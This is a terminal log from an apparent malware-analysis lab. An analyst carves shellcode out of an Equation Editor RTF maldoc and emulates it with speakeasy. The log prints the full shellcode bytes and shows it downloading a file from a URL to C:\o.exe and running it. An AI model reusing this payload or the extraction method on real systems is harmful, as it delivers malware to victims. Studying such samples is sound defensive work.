              │ jno 0xa27                       │
              └─────────────────────────────────┘
                  v
                  │
             ┌────┘
             │
         ┌──────────────────────────────────────────┐
         │  0xa27                                   │
         │ ; CODE XREF from fcn.00000975 @ 0xa25(x) │
         │ jne 0xa29                                │
         └──────────────────────────────────────────┘
             v
             │
             │
         ┌──────────────────────────────────────────┐
         │  0xa29                                   │
         │ ; CODE XREF from fcn.00000975 @ 0xa27(x) │
         │ popal                                    │
         │ add byte [eax + eax + 0x69], dh          │
         │ add byte [edi], ch                       │
         │ outsb dx, byte [esi]                     │
         │ add byte [eax], ah                       │
         │ add byte [esi], cl                       │
         │ popal                                    │
         │ add byte [eax + eax + 0x69], dh          │
         │ add byte [esi], dh                       │
         │ add byte gs:[eax], al                    │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], al                       │
         │ add byte [eax], ah                       │
         │ add byte [edx], al                       │
         │ add bh, bh                               │
         └──────────────────────────────────────────┘
[0x00000975]> quit

┌──(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ python
Python 3.11.9 (main, Apr 10 2024, 13:16:36) [GCC 13.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> data = open('temp.bin', 'rb').read()
>>> shellcode = data[0x961:]
>>> open('shellcode.bin', 'wb').write(shellcode)
1226
>>> exit()
                                                                                                                                                                                                                                           
┌──(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ source ~/Documents/reverse/pyr2/bin/activate                                                      
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ speakeasy -a 'x86' -r -t shellcode.bin -m -o "speakeasy_report" -d dmp.zip        
* exec: shellcode
0x1017: shellcode: Caught error: invalid_read
* Finished emulating
* Saving emulation report to speakeasy_report
* Saving memory dump archive to dmp.zip
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ python                                                                    
Python 3.11.9 (main, Apr 10 2024, 13:16:36) [GCC 13.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> data = open('temp.bin', 'rb').read()
>>> shellcode = data[0x00000975:]
>>> open('shellcode.bin', 'wb').write(shellcode)
1206
>>> exit()
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ speakeasy -a 'x86' -r -t shellcode.bin -m -o "speakeasy_report" -d dmp.zip
* exec: shellcode
0x1003: shellcode: Caught error: invalid_read
* Finished emulating
* Saving emulation report to speakeasy_report
* Saving memory dump archive to dmp.zip
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ python                                                                    
Python 3.11.9 (main, Apr 10 2024, 13:16:36) [GCC 13.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> data = open('temp.bin', 'rb').read()
>>> shellcode = data[0x000009a3:]
>>> open('shellcode.bin', 'wb').write(shellcode)
1160
>>> exit()
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ speakeasy -a 'x86' -r -t shellcode.bin -m -o "speakeasy_report" -d dmp.zip
* exec: shellcode
0x1078: 'kernel32.GetProcAddress(0x77000000, "LoadLibraryA")' -> 0xfeee0000
0x1087: shellcode: Caught error: invalid_read
* Saving memory dump archive to dmp.zip
* Finished emulating
* Saving emulation report to speakeasy_report
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ r2 -a 'x86' -b 32 temp.bin
[0x00000000]> s 00000933
ERROR: Cannot seek to unknown address '00000933'
[0x00000000]> s 0x00000933
[0x00000933]> aaaa
INFO: Analyze all flags starting with sym. and entry0 (aa)
INFO: Analyze imports (af@@@i)
INFO: Analyze symbols (af@@@s)
INFO: Analyze all functions arguments/locals (afva@@@F)
INFO: Analyze function calls (aac)
INFO: find and analyze function preludes (aap)
INFO: Analyze len bytes of instructions for references (aar)
INFO: Finding and parsing C++ vtables (avrr)
INFO: Analyzing methods (af @@ method.*)
INFO: Recovering local variables (afva@@@F)
INFO: Type matching analysis for all functions (aaft)
INFO: Propagate noreturn information (aanr)
INFO: Scanning for strings constructed in code (/azs)
INFO: Enable anal.types.constraint for experimental type propagation
[0x00000933]> pdf
            ;-- eip:
┌ 46: fcn.00000933 ();
│           0x00000933      48             dec eax
│           0x00000934      90             nop
│           0x00000935      5d             pop ebp
│           0x00000936      006c9c5b       add byte [esp + ebx*4 + 0x5b], ch
│           0x0000093a      0000           add byte [eax], al
│           0x0000093c      0000           add byte [eax], al
│           0x0000093e      0003           add byte [ebx], al
│           0x00000940      0101           add dword [ecx], eax
│           0x00000942      030a           add ecx, dword [edx]
│           0x00000944      0a01           or al, byte [ecx]
│           0x00000946      085a5a         or byte [edx + 0x5a], bl
│           0x00000949      b844eb7112     mov eax, 0x1271eb44
│           0x0000094e      ba78563412     mov edx, 0x12345678         ; 'xV4\x12'
│           0x00000953      31d0           xor eax, edx
│           0x00000955      8b08           mov ecx, dword [eax]
│           0x00000957      8b09           mov ecx, dword [ecx]
│           0x00000959      8b09           mov ecx, dword [ecx]
│           0x0000095b      6683c13c       add cx, 0x3c
└           0x0000095f      ffe1           jmp ecx
[0x00000933]> quit
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ python                                                                    
Python 3.11.9 (main, Apr 10 2024, 13:16:36) [GCC 13.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> data = open('temp.bin', 'rb').read()
>>> shellcode = data[0x00000933:]
>>> open('shellcode.bin', 'wb').write(shellcode)
1272
>>> exit()
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ speakeasy -a 'x86' -r -t shellcode.bin -m -o "speakeasy_report" -d dmp.zip
* exec: shellcode
0x1003: shellcode: Caught error: invalid_read
* Finished emulating
* Saving emulation report to speakeasy_report
* Saving memory dump archive to dmp.zip
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ xxd shellcode.bin 
00000000: 4890 5d00 6c9c 5b00 0000 0000 0301 0103  H.].l.[.........
00000010: 0a0a 0108 5a5a b844 eb71 12ba 7856 3412  ....ZZ.D.q..xV4.
00000020: 31d0 8b08 8b09 8b09 6683 c13c ffe1 9090  1.......f..<....
00000030: 9090 9090 9090 9090 9090 9090 9090 9090  ................
00000040: 9090 1421 4000 0000 9090 9090 9090 9090  ...!@...........
00000050: 9090 9090 9090 9090 9090 9090 9090 9090  ................
00000060: 9090 9090 9090 9090 9090 9090 9090 9090  ................
00000070: 33c9 648b 4130 8b40 0c8b 7014 ad96 ad8b  3.d.A0.@..p.....
00000080: 5810 8b53 3c03 d38b 5278 03d3 8b72 2003  X..S<...Rx...r .
00000090: f333 c941 ad03 c381 3847 6574 5075 f481  .3.A....8GetPu..
000000a0: 7804 726f 6341 75eb 8178 0864 6472 6575  x.rocAu..x.ddreu
000000b0: e28b 7224 03f3 668b 0c4e 498b 721c 03f3  ..r$..f..NI.r...
000000c0: 8b14 8e03 d333 c951 682e 6578 6568 433a  .....3.Qh.exehC:
000000d0: 5c6f 5352 5168 6172 7941 684c 6962 7268  \oSRQharyAhLibrh
000000e0: 4c6f 6164 5453 ffd2 83c4 0c59 5051 66b9  LoadTS.....YPQf.
000000f0: 4500 7100 7500 6100 7400 6900 6f00 6e00  E.q.u.a.t.i.o.n.
00000100: 2000 4e00 6100 7400 6900 7600 6500 0000   .N.a.t.i.v.e...
00000110: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000120: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000130: 2000 0200 ffff ffff ffff ffff ffff ffff   ...............
00000140: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000150: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000160: 0000 0000 0400 0000 b502 0000 0000 0000  ................
00000170: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000180: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000190: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000001a0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000001b0: 0000 0000 ffff ffff ffff ffff ffff ffff  ................
000001c0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000001d0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000001e0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000001f0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000200: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000210: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000220: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000230: 0000 0000 ffff ffff ffff ffff ffff ffff  ................
00000240: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000250: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000260: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000270: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000280: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000290: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000002a0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000002b0: 0000 0000 ffff ffff ffff ffff ffff ffff  ................
000002c0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000002d0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000002e0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000002f0: 6c6c 5168 6f6e 2e64 6875 726c 6d54 ffd0  llQhon.dhurlmT..
00000300: 83c4 108b 5424 0433 c951 66b9 6541 5133  ....T$.3.Qf.eAQ3
00000310: c968 6f46 696c 686f 6164 5468 6f77 6e6c  .hoFilhoadThownl
00000320: 6855 524c 4454 50ff d233 c98d 5424 2451  hURLDTP..3..T$$Q
00000330: 5152 eb47 51ff d083 c41c 33c9 5a5b 5352  QR.GQ.....3.Z[SR
00000340: 5168 7865 6361 884c 2403 6857 696e 4554  Qhxeca.L$.hWinET
00000350: 53ff d26a 058d 4c24 1851 ffd0 83c4 0c5a  S..j..L$.Q.....Z
00000360: 5b68 6573 7361 836c 2403 6168 5072 6f63  [hessa.l$.ahProc
00000370: 6845 7869 7454 53ff d2ff d0e8 b4ff ffff  hExitTS.........
00000380: 6874 7470 733a 2f2f 7261 772e 6769 7468  https://raw.gith
00000390: 7562 7573 6572 636f 6e74 656e 742e 636f  ubusercontent.co
000003a0: 6d2f 6163 6369 6465 6e74 616c 7265 6265  m/accidentalrebe
000003b0: 6c2f 6163 6369 6465 6e74 616c 7265 6265  l/accidentalrebe
000003c0: 6c2e 636f 6d2f 6768 2d70 6167 6573 2f74  l.com/gh-pages/t
000003d0: 6865 6d65 2f69 6d61 6765 732f 7465 7374  heme/images/test
000003e0: 2e70 6e67 0000 0000 0000 0000 0000 0000  .png............
000003f0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000400: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000410: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000420: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000430: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000440: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000450: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000460: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000470: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000480: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000490: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000004a0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000004b0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000004c0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000004d0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000004e0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000004f0: 0105 0000 0000 0000                      ........
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ python
Python 3.11.9 (main, Apr 10 2024, 13:16:36) [GCC 13.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> data = open('temp.bin', 'rb').read()
>>> data[0x00000933:0x00000933 + 0xf0]
b'H\x90]\x00l\x9c[\x00\x00\x00\x00\x00\x03\x01\x01\x03\n\n\x01\x08ZZ\xb8D\xebq\x12\xbaxV4\x121\xd0\x8b\x08\x8b\t\x8b\tf\x83\xc1<\xff\xe1\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x14!@\x00\x00\x00\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x903\xc9d\x8bA0\x8b@\x0c\x8bp\x14\xad\x96\xad\x8bX\x10\x8bS<\x03\xd3\x8bRx\x03\xd3\x8br \x03\xf33\xc9A\xad\x03\xc3\x818GetPu\xf4\x81x\x04rocAu\xeb\x81x\x08ddreu\xe2\x8br$\x03\xf3f\x8b\x0cNI\x8br\x1c\x03\xf3\x8b\x14\x8e\x03\xd33\xc9Qh.exehC:\\oSRQharyAhLibrhLoadTS\xff\xd2\x83\xc4\x0cYPQf\xb9'
>>> shellcode = data[0x00000933:0x00000933 + 0xf0] + data[0x00000933 + 0x2f0:]
>>> open('shellcode.bin', 'wb').write(shellcode)
760
>>> exit()
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ speakeasy -a 'x86' -r -t shellcode.bin -m -o "speakeasy_report" -d dmp.zip
* exec: shellcode
0x1003: shellcode: Caught error: invalid_read
* Finished emulating
* Saving emulation report to speakeasy_report
* Saving memory dump archive to dmp.zip
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ python                                                                    
Python 3.11.9 (main, Apr 10 2024, 13:16:36) [GCC 13.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> data = open('temp.bin', 'rb').read()
>>> shellcode = data[0x00000933 + 0x30:0x00000933 + 0xf0] + data[0x00000933 + 0x2f0:]
>>> open('shellcode.bin', 'wb').write(shellcode)
712
>>> exit()
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ speakeasy -a 'x86' -r -t shellcode.bin -m -o "speakeasy_report" -d dmp.zip
* exec: shellcode
0x1015: shellcode: Caught error: invalid_read
* Finished emulating
* Saving emulation report to speakeasy_report
* Saving memory dump archive to dmp.zip
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ xxd shellcode.bin
00000000: 9090 9090 9090 9090 9090 9090 9090 9090  ................
00000010: 9090 1421 4000 0000 9090 9090 9090 9090  ...!@...........
00000020: 9090 9090 9090 9090 9090 9090 9090 9090  ................
00000030: 9090 9090 9090 9090 9090 9090 9090 9090  ................
00000040: 33c9 648b 4130 8b40 0c8b 7014 ad96 ad8b  3.d.A0.@..p.....
00000050: 5810 8b53 3c03 d38b 5278 03d3 8b72 2003  X..S<...Rx...r .
00000060: f333 c941 ad03 c381 3847 6574 5075 f481  .3.A....8GetPu..
00000070: 7804 726f 6341 75eb 8178 0864 6472 6575  x.rocAu..x.ddreu
00000080: e28b 7224 03f3 668b 0c4e 498b 721c 03f3  ..r$..f..NI.r...
00000090: 8b14 8e03 d333 c951 682e 6578 6568 433a  .....3.Qh.exehC:
000000a0: 5c6f 5352 5168 6172 7941 684c 6962 7268  \oSRQharyAhLibrh
000000b0: 4c6f 6164 5453 ffd2 83c4 0c59 5051 66b9  LoadTS.....YPQf.
000000c0: 6c6c 5168 6f6e 2e64 6875 726c 6d54 ffd0  llQhon.dhurlmT..
000000d0: 83c4 108b 5424 0433 c951 66b9 6541 5133  ....T$.3.Qf.eAQ3
000000e0: c968 6f46 696c 686f 6164 5468 6f77 6e6c  .hoFilhoadThownl
000000f0: 6855 524c 4454 50ff d233 c98d 5424 2451  hURLDTP..3..T$$Q
00000100: 5152 eb47 51ff d083 c41c 33c9 5a5b 5352  QR.GQ.....3.Z[SR
00000110: 5168 7865 6361 884c 2403 6857 696e 4554  Qhxeca.L$.hWinET
00000120: 53ff d26a 058d 4c24 1851 ffd0 83c4 0c5a  S..j..L$.Q.....Z
00000130: 5b68 6573 7361 836c 2403 6168 5072 6f63  [hessa.l$.ahProc
00000140: 6845 7869 7454 53ff d2ff d0e8 b4ff ffff  hExitTS.........
00000150: 6874 7470 733a 2f2f 7261 772e 6769 7468  https://raw.gith
00000160: 7562 7573 6572 636f 6e74 656e 742e 636f  ubusercontent.co
00000170: 6d2f 6163 6369 6465 6e74 616c 7265 6265  m/accidentalrebe
00000180: 6c2f 6163 6369 6465 6e74 616c 7265 6265  l/accidentalrebe
00000190: 6c2e 636f 6d2f 6768 2d70 6167 6573 2f74  l.com/gh-pages/t
000001a0: 6865 6d65 2f69 6d61 6765 732f 7465 7374  heme/images/test
000001b0: 2e70 6e67 0000 0000 0000 0000 0000 0000  .png............
000001c0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000001d0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000001e0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000001f0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000200: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000210: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000220: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000230: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000240: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000250: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000260: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000270: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000280: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000290: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000002a0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000002b0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000002c0: 0105 0000 0000 0000                      ........
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ python                                                                    
Python 3.11.9 (main, Apr 10 2024, 13:16:36) [GCC 13.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> data = open('temp.bin', 'rb').read()
>>> shellcode = data[0x00000933 + 0x50:0x00000933 + 0xf0] + data[0x00000933 + 0x2f0:]
>>> open('shellcode.bin', 'wb').write(shellcode)
680
>>> exit()
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ speakeasy -a 'x86' -r -t shellcode.bin -m -o "speakeasy_report" -d dmp.zip
* exec: shellcode
0x1098: 'kernel32.GetProcAddress(0x77000000, "LoadLibraryA")' -> 0xfeee0000
0x10b0: 'kernel32.LoadLibraryA("urlmon.dll")' -> 0x54500000
0x10d9: 'kernel32.GetProcAddress(0x54500000, "URLDownloadToFileA")' -> 0xfeee0001
0x10e7: 'urlmon.URLDownloadToFileA(0x0, "https://raw.githubusercontent.com/accidentalrebel/accidentalrebel.com/gh-pages/theme/images/test.png", "C:\\o.exe", 0x0, 0x0)' -> 0x0
0x1103: 'kernel32.GetProcAddress(0x77000000, "WinExec")' -> 0xfeee0002
0x110c: 'kernel32.WinExec("C:\\o.exe", 0x5)' -> 0x20
0x1129: 'kernel32.GetProcAddress(0x77000000, "ExitProcess")' -> 0xfeee0003
0x112b: 'kernel32.ExitProcess(0x74697845)' -> 0x0
* Finished emulating
* Saving emulation report to speakeasy_report
* Saving memory dump archive to dmp.zip
                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ cat speakeasy_report
{
    "path": "shellcode.bin",
    "sha256": "5ab8005e181f351930d9445ddc7aa533c422be2b0d67fd88e3cd67f333e5d501",
    "size": 680,
    "arch": "x86",
    "mem_tag": "emu.shellcode.5ab8005e181f351930d9445ddc7aa533c422be2b0d67fd88e3cd67f333e5d501",
    "emu_version": "1.5.11",
    "os_run": "windows.6_1",
    "report_version": "1.1.0",
    "emulation_total_runtime": 0.438,
    "timestamp": 1726552231,
    "strings": {
        "static": {
            "ansi": [
                "8GetPu",
                "rocAu",
                "ddreu",
                "Qh.exehC:\\oSRQharyAhLibrhLoadTS",
                "YPQf",
                "llQhon.dhurlmT",
                "eAQ3",
                "hoFilhoadThownlhURLDTP",
                "T$$QQR",
                "Z[SRQhxeca",
                "hWinETS",
                "Z[hessa",
                "ahProchExitTS",
                "https://raw.githubusercontent.com/accidentalrebel/accidentalrebel.com/gh-pages/theme/images/test.png"
            ],
            "unicode": []
        },
        "in_memory": {
            "ansi": [
                "URLD",
                "ExitProcess",
                "C:\\o.exe"
            ],
            "unicode": []
        }
    },
    "entry_points": [
        {
            "ep_type": "shellcode",
            "start_addr": "0x1000",
            "ep_args": [
                "0x41420000",
                "0x41421000",
                "0x41422000",
                "0x41423000"
            ],
            "instr_count": 1734,
            "apihash": "56cf92b7156ef630318f008108261329c65e4448392886482558299f3914b237",
            "apis": [
                {
                    "pc": "0x1098",
                    "api_name": "kernel32.GetProcAddress",
                    "args": [
                        "0x77000000",
                        "LoadLibraryA"
                    ],
                    "ret_val": "0xfeee0000"
                },
                {
                    "pc": "0x10b0",
                    "api_name": "kernel32.LoadLibraryA",
                    "args": [
                        "urlmon.dll"
                    ],
                    "ret_val": "0x54500000"
                },
                {
                    "pc": "0x10d9",
                    "api_name": "kernel32.GetProcAddress",
                    "args": [
                        "0x54500000",
                        "URLDownloadToFileA"
                    ],
                    "ret_val": "0xfeee0001"
                },
                {
                    "pc": "0x10e7",
                    "api_name": "urlmon.URLDownloadToFileA",
                    "args": [
                        "0x0",
                        "https://raw.githubusercontent.com/accidentalrebel/accidentalrebel.com/gh-pages/theme/images/test.png",
                        "C:\\o.exe",
                        "0x0",
                        "0x0"
                    ],
                    "ret_val": "0x0"
                },
                {
                    "pc": "0x1103",
                    "api_name": "kernel32.GetProcAddress",
                    "args": [
                        "0x77000000",
                        "WinExec"
                    ],
                    "ret_val": "0xfeee0002"
                },
                {
                    "pc": "0x110c",
                    "api_name": "kernel32.WinExec",
                    "args": [
                        "C:\\o.exe",
                        "0x5"
                    ],
                    "ret_val": "0x20"
                },
                {
                    "pc": "0x1129",
                    "api_name": "kernel32.GetProcAddress",
                    "args": [
                        "0x77000000",
                        "ExitProcess"
                    ],
                    "ret_val": "0xfeee0003"
                },
                {
                    "pc": "0x112b",
                    "api_name": "kernel32.ExitProcess",
                    "args": [
                        "0x74697845"
                    ],
                    "ret_val": "0x0"
                }
            ],
            "ret_val": "0xfeee0003",
            "error": {},
            "network_events": {
                "dns": [
                    {
                        "query": "raw.githubusercontent.com",
                        "response": ""
                    }
                ],
                "traffic": []
            },
            "file_access": [
                {
                    "event": "create",
                    "path": "C:\\o.exe"
                },
                {
                    "event": "write",
                    "path": "C:\\o.exe"
                }
            ],
            "process_events": [
                {
                    "event": "create",
                    "pid": 1292,
                    "path": "C:\\o.exe",
                    "cmdline": "C:\\o.exe"
                }
            ],
            "mem_access": [
                {
                    "tag": "emu.shellcode.5ab8005e181f351930d9445ddc7aa533c422be2b0d67fd88e3cd67f333e5d501.0x1000",
                    "base": "0x1000",
                    "reads": 0,
                    "writes": 0,
                    "execs": 1734
                },
                {
                    "tag": "emu.segment.fs.0x4000",
                    "base": "0x4000",
                    "reads": 1,
                    "writes": 0,
                    "execs": 0
                },
                {
                    "tag": "emu.struct.PEB.0x12b0",
                    "base": "0x12b0",
                    "reads": 1,
                    "writes": 0,
                    "execs": 0
                },
                {
                    "tag": "emu.struct.PEB_LDR_DATA.0x6000",
                    "base": "0x6000",
                    "reads": 1,
                    "writes": 0,
                    "execs": 0
                },
                {
                    "tag": "emu.struct.LDR_DATA_TABLE_ENTRY.0x17d0",
                    "base": "0x17d0",
                    "reads": 1,
                    "writes": 0,
                    "execs": 0
                },
                {
                    "tag": "emu.struct.LDR_DATA_TABLE_ENTRY.0x1850",
                    "base": "0x1850",
                    "reads": 1,
                    "writes": 0,
                    "execs": 0
                },
                {
                    "tag": "emu.struct.LDR_DATA_TABLE_ENTRY.0x18d0",
                    "base": "0x18d0",
                    "reads": 1,
                    "writes": 0,
                    "execs": 0
                },
                {
                    "tag": "emu.module.kernel32.0x77000000",
                    "base": "0x77000000",
                    "reads": 650,
                    "writes": 0,
                    "execs": 0
                },
                {
                    "tag": "emu.stack.0x1200000",
                    "base": "0x1200000",
                    "reads": 7,
                    "writes": 54,
                    "execs": 0
                }
            ],
            "sym_accesses": [
                {
                    "symbol": "kernel32.GetProcAddress",
                    "reads": 0,
                    "writes": 0,
                    "execs": 4
                }
            ],
            "dynamic_code_segments": []
        }
    ]
}                                                                                                                                                                                                                                           
┌──(pyr2)─(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ python rtfdump.py -s a -d c39-EmprisaMaldoc.rtf
\ansi\ansicpg1252\deff0\nouicompat\deflang1033{\fonttbl{\f0\fnil\fcharset0 Calibri;}}
{\*\generator Riched20 6.3.9600}\viewkind4\uc1
\pard\sa200\sl276\slmult1\f0\fs22\lang9{\object\objemb\objupdate{\*\objclass Equation.3}\objw380\objh260{\*\objdata 01050000020000000B0000004571756174696F6E2E33000000000000000000000E0000D0CF11E0A1B11AE1000000000000000000000000000000003E000300FEFF0900060000000000000000000000010000000100000000000000001000000200000001000000FEFFFFFF0000000000000000FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFDFFFFFF04000000FEFFFFFF05000000FEFFFFFFFEFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF